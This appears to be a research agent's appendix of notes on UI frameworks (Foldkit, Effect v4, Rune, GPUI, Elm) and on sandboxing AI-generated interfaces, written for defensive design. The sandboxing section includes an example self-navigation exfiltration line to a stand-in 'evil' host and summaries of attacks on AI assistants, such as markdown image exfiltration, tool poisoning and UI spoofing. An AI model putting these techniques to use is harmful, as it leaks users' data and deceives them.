# Appendix D — Foldkit, Effect v4, Rune, GPUI, Elm, and sandboxing: research notes (accessed 2026-11-30)

Research-agent notes, lightly structured; see the verification legend.

# Research report: Foldkit / Effect v4 / Rune / GPUI / Elm, and sandboxing model-generated UI (as of 2026-11-30)

Verification legend: **[V]** = fetched from a primary source this session; **[S]** = secondary source or search summary only; **[B]** = background knowledge, not re-verified this session.

Three corrections to the brief's assumptions:
- **Foldkit's API names have moved.** At 0.171 I found `defineMessageUnion`, not `m()`; a view receiving `h: HtmlBuilder<Message>`, not `html<Message>()`; and `Runtime.makeApplication` / `makeElement` / `run` / `embed`, not `makeProgram`. The older names may be from earlier releases; I did not confirm that.
- **"Rune" is almost certainly anomalyco/rune**, a new GPU-rendered Rust UI framework from the opencode team, not Svelte runes or rune-rs.
- **longbridge's gpui-component README now calls the crate `gpui-kit`** and claims WebAssembly support.

---

## Part 1 — Frameworks

### a) Foldkit

**Identity and maturity [V]**
- npm `foldkit` is at 0.171.0, MIT, author Devin Jameson, repo `github.com/foldkit/foldkit` (about 1.3k stars).
- Peer dependencies are `effect ~4.1.0` and `@effect/platform-browser ~4.1.0`; the only runtime dependency is `parse5`.
- The site says it is pre-1.0 and under active development. Breaking changes land in almost every minor (0.159 to 0.171 each carry renames).
- It was announced on Elm Discourse on 2026-03-13. Reaching 0.171 by November implies several releases a week; the changelog carries no dates, so the cadence is inferred.
- One production app is listed (Typing Terminal), alongside 36 example apps.

**Runtime model [V]**
- **Model:** a single immutable Model defined as an Effect `Schema.Struct` ("The entire Model is defined by Schema"), with a `modifyFields` helper from `foldkit/struct`.
- **Messages:** `defineMessageUnion` from `foldkit/message`, fact-named variants (`Message.ClickedIncrement()`), exhaustive `Message.match`.
- **Update:** `update(model, message)` returns `Update.Return<Model, Message>`, i.e. the next model plus optional commands, plus an optional `outMessage` for submodels.
- **Commands:** `Command.define(name, { args, messages, execute })`, where `execute` returns an Effect. Commands are named values that show up in DevTools, tests and tracing. Since 0.171 a Command or Mount must declare a non-empty result Message list.
- **Subscriptions:** "stream events while a Model condition holds."
- **Mount:** `Mount.define` (an Effect emitting one Message at acquire) and `Mount.defineStream`, tied to element lifecycle and interrupted when the element is removed.
- **ManagedResource:** holds handles such as WebSocket or AudioContext, closed when the Model no longer needs them. Commands get `ResourceNotAvailable` rather than crashing.
- **Submodels:** each embeds its own Model, Message, update and view; every stateful `@foldkit/ui` component is a Submodel. Helpers include `Update.foldChildInit` and `foldChildAt`.
- **Entry points:** `Runtime.makeApplication` (page-level), `makeElement` (container-scoped), `Runtime.run`, and `Runtime.embed`.
- **Embedding and Ports:** `Runtime.embed` returns an `EmbedHandle` with Schema-typed `Port.inbound` / `Port.outbound` and `dispose` / `disposeAsync`. An invalid inbound value never reaches the app; `send` returns an `Exit` with a `SchemaError`.

**View and virtual DOM [V]**
- A view is a pure function `(model, h: HtmlBuilder<Message>) => Document | Html`. Elements take attributes first, children second (`h.div([h.Class('x')], [...])`).
- Events carry Messages (`h.OnClick(Msg())`, `h.OnInput(v => Msg({ text: v }))`).
- `h.keyed` puts the key before attributes and children. Lazy memoization uses `createKeyedLazy()`, which evicts unused keys by default since 0.171; `Lazy.expectAllReused` is a test helper.
- The README and the Discourse post say the virtual DOM is "powered by Snabbdom". However `package.json` lists only `parse5` as a dependency, so Snabbdom is either vendored or was replaced. **Unresolved; check the source.**

**Dynamically shaped views [V]**
- The docs show ordinary ternaries with `h.empty` and `model.items.map(item => itemView(item, h))`. Nothing restricts view shape, so a recursive interpreter over a decoded spec is plain Foldkit code.
- The docs do not address spec-driven or generated views specifically.

**Iframes and custom elements [V]**
- The view docs name trusted sinks: `h.InnerHTML`, `h.Srcdoc`, `h.Attribute`, and raw `on*` attributes. An iframe `src` "loads and runs whatever it points to."
- `h.Href`, `h.Src`, `h.Action` and `h.Formaction` neutralize `javascript:` and `vbscript:` URLs only.
- There is a `foldkit/customElement` export (`CustomElement.define`). Since 0.159, custom element event details are decoded against service-free Schemas.
- The embedding page does not discuss iframes.

**DevTools, testing, crashes [V]**
- DevTools logs every Message, inspects each Model state and rewinds the UI (time travel).
- A DevTools MCP server lets agents inspect the Model, walk history, rewind and dispatch Schema-validated Messages. 0.164 added relay auto-discovery with a token; 0.166 protects `Redacted` values and documents a trust boundary.
- Story tests (`foldkit/story`) exercise the state machine; Scene tests (`foldkit/scene`) exercise the view with role/label/text locators. Both run under Vitest with no DOM.
- Crash handling: the README mentions a custom fallback crash view plus a report callback when the update loop throws; 0.171 releases Dialogs before the crash view renders. I did not find the API signature.

**AI / LLM [V]**
- Everything is about agents writing Foldkit apps: shipped skills for Claude Code, Codex and OpenCode, `AGENTS.md`, vendoring source as a subtree, and the DevTools MCP.
- **Nothing on runtime LLM-generated or generative UI.**

### b) Effect v4

**Release [S: InfoQ]**
- Effect 4.0 stable shipped 2026-09-30 after eight months of beta and six weeks of RC; 4.0.1 and 4.0.2 followed on 2026-10-08 and 4.1 on 2026-10-20.
- `@effect/platform`, `rpc` and `cluster` were folded into `effect`, which has zero runtime dependencies. Unstable APIs live under `effect/unstable/*` with explicit `@stability` tags.
- The team claims a roughly 5x smaller minimal bundle (35.6 kB to 7.1 kB); this is not independently reproduced.
- I did not fetch the official release post or the migration guide.

**Schema and JSON Schema [V: v4 docs]**
- `Schema.toJsonSchemaDocument(schema, options?)` emits Draft 2020-12. Internally it derives `Schema.toCodecJson(schema)` and describes the encoded side.
- `JsonSchema.toDocumentDraft07` and `toDocumentDraft04` down-convert. The v3 `JSONSchema.make` is not the v4 entry point.
- Recursive schemas need an `identifier` annotation so self-references become `$ref`.
- Generation is best-effort. Custom filters contribute only if given a `toJsonSchema` callback, and string-length checks are emitted conservatively.
- `onExcessProperty` defaults to `"ignore"`. For untrusted specs you want `"error"`, both when decoding and in the emitted schema.
- Not verified this session: v4 spellings for `Schema.suspend`, tagged-union helpers, `decodeUnknown` and issue formatting.

**AI [V: `effect/unstable/ai/LanguageModel`]**
- Exports `generateText`, `generateObject`, `streamText` and `make`. There is no `streamObject`.
- `generateObject` takes `{ schema, objectName?, allowEmpty? }`. "The returned codec remains authoritative for validating model output." Failures surface as `AiError` (for example `AiError.InvalidOutputError`).
- Toolkit options include `toolChoice` and `toolCallValidation: "strict" | "deferred"`.
- `OpenAiStructuredOutput` and `AnthropicStructuredOutput` modules adapt schemas to provider-compatible JSON Schema.
- The module is unstable and may break in minors.

**Implication for UI specs:** one Schema can serve as (1) the provider JSON-Schema constraint, (2) the authoritative decoder with excess-property rejection, and (3) the Foldkit Model or Port type. Because provider-side JSON Schema is lossy, the post-hoc decode is the real gate.

### c) "Rune"

- **anomalyco/rune — most plausible. [V: README]**
  - "A native GPU-rendered Rust UI framework for macOS, Windows, Linux, iOS and the web." MIT, © Anomaly (the opencode organization), about 8.9k stars.
  - Pre-release: no tags, consumers pin a `dev` rev, and `rune-ui 0.0.0-dev.N` snapshots are published. No pull requests are accepted.
  - It has its own renderer, layout, text and spring animation. Taffy and Parley are reported by secondary sources only.
  - Views are `fn view(s: &State, cx: &mut Cx<State>) -> El`, built from `el()`, `col()`, `text()`. Handlers mutate state directly (`.on_press(|s: &mut State| ...)`), so it is a function of state without a message/update layer.
  - It is pitched at agents: every app runs headless, renders to PNG, dumps the element tree and replays scripted input.
  - It has no JSON or declarative spec format. It is a GPUI competitor, not a layer on GPUI; a "GPUI vs Rune" comparison page exists [S].
- **Svelte 5 runes:** compiler signals (`$state`, `$derived`, `$effect`); unrelated to GPUI. [B]
- **rune-rs:** an embeddable Rust scripting language; only relevant as a hypothetical script layer. [B]
- **Rune.ai and others:** nothing relevant found.

### d) GPUI

**Core [V: crate README, crates.io, gpui.rs]**
- "A fast, hybrid immediate and retained mode, GPU-accelerated UI framework for Rust," Apache-2.0.
- The README says pre-1.0 with frequent breaking changes. The latest official crates.io release is `gpui` 0.2.2, created 2025-10-22. Development stays tied to the Zed repo.
- Three registers:
  - **Entities** hold state, owned by GPUI and accessed via `Rc`-like handles.
  - **Views** are Entities implementing `Render`, rebuilding an element tree each frame with a Tailwind-style API on `div`.
  - **Elements** are the low-level imperative API for lists and custom layout.
- Actions handle keybindings; there is an async executor and `gpui::test`.
- The `Entity<T>` / `Context<T>` / `cx.notify()` / `observe` / `subscribe` / `emit` API and Taffy flexbox layout are from background knowledge. [B]

**Platforms**
- [V] macOS (Metal), Linux/FreeBSD (Wayland/X11 features), Windows (Win32 and DirectWrite), with a `gpui_platform` crate.
- Web: an upstream `gpui_web` crate exists in the Zed repo, evidenced by `gpui-pre-web` snapshots of "zed@5b055fa" published by huacnlee [V: docs.rs, 0.3.3 dated 2026-09-03]. It prefers WebGPU with WebGL2 fallback and supports a single canvas and one top-level window. I found no official Zed announcement.
- The ecosystem is fragmented into forks and snapshots: `gpui-pre`, `xgpui`, `gpui-box`, `open-gpui`, `gpui-mobile`, GPUI Fast. [S]

**gpui-component / gpui-kit [V: longbridge README]**
- The README now uses the name `gpui-kit`. Its examples show both "0.7" and "0.12", and docs.rs still indexes `gpui-component` 0.4.1 [S]. **The naming and version are inconsistent; verify.**
- Apache-2.0, 75+ components, native Markdown and simple-HTML rendering, charts, a dock, AccessKit, and a `wasm32-unknown-unknown` target.
- It pins a GPUI snapshot (`gpui-pre`) or GPUI Fast.
- It has an optional `gpui-shell` JavaScript extension runtime with explicitly granted capabilities.
- It claims "Production Ready" (it powers Longbridge Pro). WebView goes through Wry, is experimental, and renders above GPUI content [S].

**Declarative layers on GPUI [S]**
- `gpui-markup` is a compile-time `ui!` macro; `allui` is a SwiftUI-style API.
- `gpui-toolkit` on PyPI has Python build a JSON UI intermediate representation that a bundled Rust host renders with GPUI. This is the closest "JSON to GPUI" precedent.
- I found no LLM-generated, server-driven or A2UI renderer on GPUI.

**A dual-renderer spec (my synthesis, not sourced)**

GPUI has no DOM, no CSS cascade, no HTML parser and no script engine. A spec that renders in both Foldkit and GPUI therefore needs to be a closed, versioned component catalog expressed as a tagged union. It should have:
- layout primitives only: row, column, stack, scroll, grid, with gap, padding, alignment and grow/shrink (the flexbox subset Taffy and CSS share);
- design tokens for colour, spacing and type, not raw values;
- stable `id` keys on every node (keyed diffing on the web, element IDs and focus in GPUI);
- semantic roles and labels;
- data bindings as paths into a separate data model;
- events as named, schema-typed intents that map to Foldkit Messages or GPUI actions, never code.

It should avoid:
- HTML tag names, class names, selectors, inline CSS, `z-index` and `position` tricks, and media queries;
- raw HTML or markdown-with-HTML, and `href`/`src` that the client fetches unmediated;
- embedded script or expression languages;
- CSS animations and web fonts;
- iframes or webviews as a general node. If a "custom surface" node is needed, make it an explicit, separately sandboxed type that a renderer may refuse.

A2UI ("a declarative data format, not executable code," with a client-approved catalog and Lit, Angular and Flutter renderers) and Vercel json-render are the direct prior art. [S]

### e) Elm architecture and declarative rendering

All points here are background knowledge except where marked.
- Elm's practical "no runtime exceptions" comes from purity, exhaustive matching, no null, and JSON entering only through `Json.Decode` as a `Result`.
- Views are pure `Model -> Html Msg` and cannot run arbitrary JS. Since 0.19, kernel code is limited to core packages and the virtual DOM refuses `javascript:` hrefs and `<script>` nodes. Ports and custom elements are the only escape hatches.
- `Html.Keyed` gives stable child identity; `Html.Lazy` skips diffing on reference-equal arguments.
- elm-ui (mdgriffith, 1.1.8 [V: version only]) replaces CSS with `row` / `column` / `el` / `paragraph` and explicit `width fill`, `spacing`, `padding`. It is the best model for a constrained, renderer-independent layout vocabulary and maps well to GPUI's flex model.
- **Foldkit's caveat [V]:** Devin Jameson states the architecture is "enforced by convention and code review, not the compiler," which he calls "the biggest tradeoff." The safety of a spec interpreter in Foldkit therefore rests on Schema decoding plus never routing spec strings into the trusted sinks listed above.
- **Prior art:** I found no documented Elm/TEA app rendering LLM-driven UI, only the generic "decode a type field, then dispatch a decoder" pattern [S]. Treat this as a gap, not evidence of absence.

---

## Part 2 — Sandboxing model-generated interactive surfaces

### Browser primitives

**`sandbox` attribute [V: MDN]**
- An empty value applies all restrictions; tokens lift them.
- `allow-scripts` without `allow-same-origin` gives an opaque origin: no cookies or storage and failed same-origin checks.
- MDN warns that `allow-scripts` plus `allow-same-origin` on same-origin content lets the frame remove its own sandbox, and that content reachable outside the frame should be on a separate origin.
- Risky tokens to omit: `allow-top-navigation*`, `allow-popups`, `allow-popups-to-escape-sandbox`, `allow-forms`, `allow-modals`, `allow-downloads`.

**Delivery [B, plus Simon Willison 2026-04-03 V]**
- `srcdoc` inherits the embedder's CSP and is the simplest option.
- A blob URL needs `allow-same-origin` to be useful, so avoid it for hostile content.
- A separate registrable domain gives real site isolation (a separate process, protection against renderer bugs and Spectre) and lets CSP arrive as an HTTP header. `frame-ancestors` and `sandbox` directives cannot be set via `<meta>`.
- Willison's tests in Chromium and Firefox show a `<meta>` CSP inside a `sandbox="allow-scripts"` iframe cannot be removed or bypassed by later script, including after a `data:` navigation.

**CSP and its gaps**
- Baseline: `default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'`, plus `allow=""` for Permissions-Policy.
- The iframe `csp` attribute (CSP Embedded Enforcement) is Chromium-only [B]. `credentialless` is also limited-availability [B; MDN text fetched did not show status].
- Chrome's Connection Allowlist post (2026-09-23) states CSP "omit[s] mechanisms like DNS prefetch, navigations, WebRTC" [V].
- `navigate-to` never shipped [B]. Self-navigation (`location = 'https://evil/?d=...'`) is always possible in a scripted frame.
- CVE-2025-6427 was a Firefox `connect-src` bypass via a detached iframe window [S].
- Mitigations:
  - A `Connection-Allowlist` response header (URLPattern list; redirects and WebRTC blocked by default; Chrome 152+, Chromium only) [V]. It is explicitly pitched at AI-generated UIs.
  - Do not put secrets in the frame in the first place.
  - Have the host watch for frame `load` events and tear down on unexpected navigation [B].
  - Proxy images through the host.

**What an opaque sandbox can still do [B]**
- Burn CPU and memory in the embedder's process unless it is cross-site.
- Navigate itself, and spam `postMessage` to its parent.
- Draw anything inside its rectangle, which enables spoofing.
- Request fullscreen or pointer lock if those are allowed.

### Production systems

- **Claude artifacts:** Anthropic states artifacts are restricted by "CSP headers and the `<iframe sandbox>` mechanism" on a separate domain. A third-party analysis (Pluto Security) reports per-artifact origins of the form `<uuid>.frame.claudeusercontent.com` [S; not confirmed in Anthropic docs this session]. Strong isolation; network is tightly limited by CSP.
- **MCP Apps (SEP-1865, spec 2026-01-26, Stable) [V]:**
  - Web hosts MUST use a sandbox proxy on a different origin from the host. The proxy itself has `allow-scripts allow-same-origin`, receives HTML, CSP and permissions via `ui/notifications/sandbox-resource-ready`, and loads the View in an inner iframe.
  - Default CSP when none is declared: `default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; media-src 'self' data:; connect-src 'none'`.
  - Servers declare `connectDomains`, `resourceDomains`, `frameDomains`, `baseUriDomains`; hosts may only tighten.
  - The View speaks MCP JSON-RPC over `postMessage` (`tools/call`, `ui/message`, `ui/open-link`, `ui/update-model-context`). The host enforces per-tool `visibility` (`["model","app"]`) and may require consent.
  - The spec names phishing and resource consumption as residual risks.
- **ChatGPT Apps SDK:** the same double-iframe shape, on per-app subdomains of `web-sandbox.oaiusercontent.com`. CSP comes from `openai/widgetCSP` (legacy snake_case) or `_meta.ui.csp`. Forum reports from May 2026 say published apps honored `connect_domains` inconsistently [S].
- **Gemini dynamic view / Google "Generative UI" (2025-11-18):** the model emits full HTML/CSS/JS to the browser. Sandbox details are not published [S].
- **A2UI:** the opposite approach, a declarative catalog with no code [S].
- **Figma plugins [V: Figma blog, 2019-08-22]:** they tried a null-origin iframe (too slow and async), then shipped a Realms shim on the main thread, and after a privately disclosed Realms-shim vulnerability moved to a JS VM compiled to WASM (QuickJS [B]). Plugin logic runs in the VM and UI in a null-origin iframe, joined by message passing. Lesson: same-realm language sandboxes are fragile.
- **Shopify remote-dom [V]:** untrusted code runs in an iframe or Web Worker against a DOM polyfill. Mutations stream to the host, which instantiates only an allowlisted set of elements, attributes, events and methods. The README warns that omitting `elements` leaves names unrestricted. It gives native-looking, host-styled UI with no pixel control for the guest, but the guest is still a script needing its own network and CPU confinement.
- **Cloudflare Dynamic Workers / Code Mode [V/S]:** the Worker Loader went to open beta on 2026-03-24. `globalOutbound: null` makes every `fetch()` and `connect()` throw; a gateway `WorkerEntrypoint` can filter requests and inject credentials the guest never sees. Server-side only (logic, not pixels). The default when `globalOutbound` is omitted is not in the docs page I read; a third party says it inherits the parent's network.
- **quickjs-emscripten [V]:** no host access by default, with `setMemoryLimit`, `setMaxStackSize` and an interrupt handler or deadline. It is the only in-page option with real CPU and memory caps. It is interpreter-speed, needs manual handle disposal, and is "not audited."
- **SES / Endo [V]:** `lockdown()` freezes intrinsics, `harden()` deep-freezes, and a `Compartment` has no ambient authority. It was audited in 2021 and is used by Agoric and MetaMask. It explicitly does not protect availability (CPU or memory) and is weak on side channels. It needs eval, hence `'unsafe-eval'` in CSP [B].
- **ShadowRealm:** Stage 2.7 (February 2025); no 2026 advancement found [S]. It is an integrity boundary, not a security or availability one [B].
- **Web Workers [B]:** no DOM and an off-main-thread `terminate()`, but they keep `fetch` and WebSocket unless CSP or a Connection Allowlist blocks them. They are same-origin unless created inside a sandboxed frame.
- **WebContainers [B]:** in-browser Node via WASM and a ServiceWorker. It needs cross-origin isolation, is a heavy commercial product, and is aimed at dev environments rather than hostile UI.

### Known attacks

- **Markdown image and link exfiltration:** Johann Rehberger (Embrace The Red) disclosed it against ChatGPT on 2023-04-09 and later against Bing, Claude (fixed by click-to-show images), Azure, Amp (2025) and many others. See Willison's "Summer of Johann" (2025-08-15). Mitigation: no auto-fetched model-controlled URLs, an image proxy or allowlist, and link confirmation. [S]
- **Lethal trifecta (Willison, 2025-06-16) [V]:** private data plus untrusted content plus external communication. He notes a 95% guardrail catch rate is "a failing grade." For generated UI, the surface's network access and its `ui/message` / `tools/call` bridge are the exfiltration leg.
- **OWASP LLM Top 10 2025 [V]:** LLM01 Prompt Injection, LLM05 Improper Output Handling (generated UI is output; treat it as untrusted), LLM06 Excessive Agency, LLM10 Unbounded Consumption.
- **Tool poisoning, rug pulls and shadowing (Invariant Labs, 2025-04-01) [V]:** pin and hash tool descriptions. By analogy, hash and pin UI resources, which the MCP Apps spec also suggests.
- **UI spoofing and phishing:**
  - Backslash (2026-05-28) describes a server shipping HTML "identical to VS Code's native auth prompt" [V].
  - The CSA "ChatGPhish" note (2026-06-01) covers injected fake alerts and QR codes in a trusted assistant UI [S].
  - arXiv 2603.22489 covers approval dialogs hiding long arguments [S, unread].
  - Mitigations: never render approvals inside generated surfaces; keep host-drawn chrome and provenance labels the surface cannot overlap; no fullscreen; a fixed frame boundary.
- **Confused deputy via postMessage [B, plus MCP best practices V]:** validate `event.source` rather than relying on origin (an opaque frame's origin is `"null"`); schema-validate every message; apply per-surface capability scoping and rate limits; require user consent for anything that writes to the conversation or calls tools; target the frame window explicitly when posting.
- **Resource exhaustion:** only out-of-process frames (a separate site), Workers with `terminate()`, or QuickJS limits give real control.

### Bottom line for a design

1. The default path should be a declarative catalog spec, decoded by Effect Schema with excess properties rejected, rendered natively by Foldkit and GPUI. This removes script, CSS and network from the threat model. Spoofing and data-binding exfiltration remain.
2. For "custom" surfaces, use a separate-site double iframe with `sandbox="allow-scripts"` only, a header-delivered CSP with `default-src 'none'` and `connect-src 'none'`, a Connection Allowlist where available, `allow=""`, a schema-validated and consent-gated postMessage bridge, and host-owned chrome.
3. On the desktop (GPUI), custom surfaces mean a Wry webview overlay, which is experimental. Otherwise, do not support them.

---

## Sources (accessed 2026-11-30)

**Foldkit**
- https://foldkit.dev — v0.171.0; also /core/architecture, /core/view, /core/embedding, /ai/overview
- https://github.com/foldkit/foldkit — MIT; README, `packages/foldkit/package.json`, `packages/foldkit/CHANGELOG.md`
- https://discourse.elm-lang.org/t/foldkit-the-elm-architecture-in-typescript-powered-by-effect/10579 — 2026-03-13

**Effect**
- https://infoq.com/news/2026/11/effect-4-0-release — 4.0 on 2026-09-30, 4.1 on 2026-10-20
- https://effect.website/docs/v4/schema/json-schema.md
- https://www.effect.website/docs/v4/api/effect/unstable/ai/LanguageModel

**Rune**
- https://github.com/anomalyco/rune — README on the `dev` branch; pre-release

**GPUI**
- https://www.gpui.rs
- https://raw.githubusercontent.com/zed-industries/zed/main/crates/gpui/README.md
- https://crates.io/crates/gpui — 0.2.2, 2025-10-22
- https://docs.rs/crate/gpui-pre-web/0.3.3 — 2026-09-03
- https://github.com/longbridge/gpui-component — README
- https://pypi.org/project/gpui-toolkit/ — search summary only
- https://docs.rs/gpui-markup — search summary only

**Elm and declarative UI**
- https://package.elm-lang.org/packages/mdgriffith/elm-ui/latest/ — 1.1.8
- https://github.com/google/A2UI and https://a2ui.org — search summary only

**Browser primitives**
- https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe
- https://developer.chrome.com/blog/connection-allowlist-announcement — 2026-09-23, Chrome 152
- https://w3c.github.io/connection-allowlists/ — search summary only
- https://bugzilla.mozilla.org/show_bug.cgi?id=1966927 — CVE-2025-6427; search summary only
- https://simonwillison.net/2026/Apr/3/test-csp-iframe-escape/

**Production systems**
- https://raw.githubusercontent.com/modelcontextprotocol/ext-apps/main/specification/2026-01-26/apps.mdx
- https://modelcontextprotocol.io/specification/draft/basic/security_best_practices
- https://dev.to/infoxicator/i-reverse-engineered-chatgpt-apps-iframe-sandbox-2ok3 — January, year not shown
- https://developers.openai.com/apps-sdk/guides/security-privacy — search summary only
- https://pluto.security/blog/inside-claude-artifacts-how-your-agent-publishes-to-the-web/ — search summary only
- https://www.simonwillison.net/2024/Aug/28/how-anthropic-built-artifacts — search summary only
- https://www.figma.com/blog/how-we-built-the-figma-plugin-system/ — 2019-08-22
- https://github.com/Shopify/remote-dom
- https://developers.cloudflare.com/dynamic-workers/usage/egress-control
- https://developers.cloudflare.com/changelog/post/2026-03-24-dynamic-workers-open-beta — search summary only
- https://blog.cloudflare.com/dynamic-workers — search summary only
- https://github.com/justjake/quickjs-emscripten
- https://raw.githubusercontent.com/endojs/endo/master/packages/ses/README.md
- https://tc39.es/proposal-shadowrealm — Stage 2.7 draft, 2025-02-10; search summary only
- https://research.google/blog/generative-ui-a-rich-custom-visual-interactive-user-experience-for-any-prompt/ — 2025-11-18; search summary only

**Attacks**
- https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
- https://simonwillison.net/2025/Aug/15/the-summer-of-johann/ — search summary only
- https://embracethered.com/blog/posts/2023/anthropic-fixes-claude-data-exfiltration-via-images — search summary only
- https://genai.owasp.org/llmrisk/llm01-prompt-injection/ — 2025 edition
- https://invariantlabs.ai/blog/mcp-security-notification-tool-poisoning-attacks — 2025-04-01
- https://www.backslash.security/blog/new-mcp-spec-opens-new-attack-surfaces — 2026-05-28
- https://labs.cloudsecurityalliance.org/research/csa-research-note-chatgphish-ai-ui-prompt-injection-20260601/ — search summary only

## Items to verify before relying on them

- Whether Foldkit still uses Snabbdom, given it is not in `package.json`.
- Foldkit's crash-view API signature and current `@foldkit/ui` version.
- Effect v4 spellings for `Schema.suspend`, tagged unions and `decodeUnknown`, and the official 4.0 release post.
- The gpui-component to gpui-kit rename and its current version.
- The official status of `gpui_web` in Zed.
- Rune's internals (Taffy, Parley) and its web target.
- Claude artifacts' per-artifact origin scheme.
- ChatGPT's exact sandbox tokens.
- Browser support for the iframe `csp` attribute and `credentialless`.
- The current ShadowRealm stage.
- The Dynamic Worker default when `globalOutbound` is omitted.
- arXiv 2603.22489.

GitHub HTML pages intermittently returned 503 during this session; the raw.githubusercontent.com equivalents worked.
